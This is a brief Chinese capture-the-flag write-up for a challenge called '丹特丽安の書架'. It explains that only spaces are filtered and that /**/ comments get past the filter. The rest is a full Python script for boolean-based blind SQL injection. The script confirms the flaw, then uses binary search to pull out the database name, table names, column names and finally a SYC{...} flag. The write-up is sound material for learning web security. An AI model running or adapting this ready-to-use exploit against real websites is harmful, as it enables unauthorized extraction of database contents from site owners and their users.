# 丹特丽安の書架

这道题是比较简单的SQL盲注，我只ban掉了空格，用内联注释/\*\*/替代空格就OK了

参考exp:

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import re
import sys
import time
import urllib.parse
import urllib.request

URL = sys.argv[1] if len(sys.argv) > 1 else \
    "http://10087-6f0fe0e2-eacc-4cee-b269-1fef3bef42ac.challenge.ctfplus.cn/"
FLAG_RE = re.compile(r"SYC\{[^}]+\}")

def ask(expr):
    """SQL 布尔表达式 -> True/False。"""
    sql = "1'/**/and/**/(%s)#" % expr.replace(" ", "/**/")
    url = URL + "?id=" + urllib.parse.quote(sql)
    for _ in range(3):
        try:
            html = urllib.request.urlopen(url, timeout=15).read().decode("utf-8", "replace")
            return 'class="verdict yes"' in html
        except Exception:
            time.sleep(0.5)
    raise SystemExit("[-] request failed: " + expr)

def length(expr):
    lo, hi = 0, 512
    while lo < hi:
        mid = (lo + hi) // 2
        if ask("length((%s))>%d" % (expr, mid)):
            lo = mid + 1
        else:
            hi = mid
    return lo

def dump(expr):
    """二分 ascii 拖出 ((expr)) 的字符串结果。"""
    out = []
    for i in range(1, length(expr) + 1):
        lo, hi = 0, 127
        while lo < hi:
            mid = (lo + hi) // 2
            if ask("ascii(substr((%s),%d,1))>%d" % (expr, i, mid)):
                lo = mid + 1
            else:
                hi = mid
        out.append(chr(lo))
    return "".join(out)

def lit(s):
    return "'" + s.replace("'", "''") + "'"

def rows(expr):
    return [x for x in dump(expr).split(",") if x]

def main():
    print("[*] target:", URL)
    if not ask("1=1") or ask("1=2"):
        raise SystemExit("[-] not injectable")
    print("[+] injection confirmed")

    db = dump("select database()")
    print("[+] database:", db)

    tables = rows(
        "select group_concat(table_name) from information_schema.tables "
        "where table_schema=%s" % lit(db))
    print("[+] tables:", ", ".join(tables))

    for table in tables:
        cols = rows(
            "select group_concat(column_name) from information_schema.columns "
            "where table_schema=%s and table_name=%s" % (lit(db), lit(table)))
        print("[+] columns: %s -> %s" % (table, ", ".join(cols)))

        # 不知道哪个列是 flag，逐列试 SYC{ 前缀
        for col in cols:
            like = "like 'SYC{%'"
            if not ask("exists(select 1 from `%s` where `%s` %s)"
                       % (table, col, like)):
                continue
            flag = dump("select `%s` from `%s` where `%s` %s"
                        % (col, table, col, like))
            m = FLAG_RE.search(flag)
            if m:
                print("\n[+] FLAG:", m.group(0))
                return

    raise SystemExit("[-] flag not found")

if __name__ == "__main__":
    main()

```
